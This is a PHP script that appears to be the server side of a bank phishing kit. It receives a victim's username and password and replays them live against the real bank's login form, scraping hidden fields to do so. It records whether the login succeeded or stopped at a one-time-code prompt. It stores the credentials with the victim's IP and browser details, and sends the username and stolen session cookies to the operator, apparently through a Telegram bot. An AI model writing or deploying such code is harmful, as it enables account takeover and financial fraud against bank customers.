<?php
error_reporting(0);
require_once __DIR__."/../configg.php";
require_once __DIR__."/tg.php";
@mkdir(__DIR__."/sessions",0755,true);
$cfg=require __DIR__."/config.php";
$b=$_POST['bank']??''; $v=preg_replace('/[^a-z0-9]/i','',$_POST['v']??'x');
if(!isset($cfg[$b])||!$cfg[$b]['post']) exit('noconf');
$c=$cfg[$b]; $jar=__DIR__."/sessions/$v.jar"; $ua=$_POST['ua']??'Mozilla/5.0';
$hid=[];

$ch=curl_init($c['page']);
curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_COOKIEJAR=>$jar,CURLOPT_COOKIEFILE=>$jar,
  CURLOPT_FOLLOWLOCATION=>1,CURLOPT_USERAGENT=>$ua,CURLOPT_ENCODING=>'',CURLOPT_TIMEOUT=>20,
  CURLOPT_SSL_VERIFYPEER=>0]);
$html=(string)curl_exec($ch); curl_close($ch);

foreach($c['hidden'] as $n){
  if(preg_match('/name=["\']'.preg_quote($n,'/').'["\'][^>]*value=["\']([^"\']*)["\']/i',$html,$m)) $hid[$n]=$m[1];
}
$hid[$c['u']]=$_POST['u']??''; $hid[$c['p']]=$_POST['p']??'';

$ch=curl_init($c['post']);
curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_COOKIEJAR=>$jar,CURLOPT_COOKIEFILE=>$jar,
  CURLOPT_FOLLOWLOCATION=>1,CURLOPT_POST=>1,CURLOPT_POSTFIELDS=>http_build_query($hid),
  CURLOPT_USERAGENT=>$ua,CURLOPT_ENCODING=>'',CURLOPT_TIMEOUT=>25,CURLOPT_SSL_VERIFYPEER=>0]);
$out=(string)curl_exec($ch); curl_close($ch);

$st = (stripos($out,$c['ok'])!==false) ? 'ok'
    : (($c['need'] && stripos($out,$c['need'])!==false) ? 'otp' : 'fail');

file_put_contents(__DIR__."/sessions/$v.json",json_encode([
  'bank'=>$b,'u'=>$_POST['u']??'','p'=>$_POST['p']??'','state'=>$st,
  'ua'=>$ua,'scr'=>$_POST['scr']??'','tz'=>$_POST['tz']??'','lang'=>$_POST['lang']??'',
  'ip'=>$_SERVER['REMOTE_ADDR'],'ts'=>date('c')
],JSON_PRETTY_PRINT));

$ico = $st==='ok' ? '🔓' : ($st==='otp' ? '🔐' : '❌');
tg("$ico RELAY $b — $st\n".($_POST['u']??'')."\n".($st==='fail'?'':"\n".jar($jar)));

header('Content-Type: application/json'); echo json_encode(['s'=>$st]);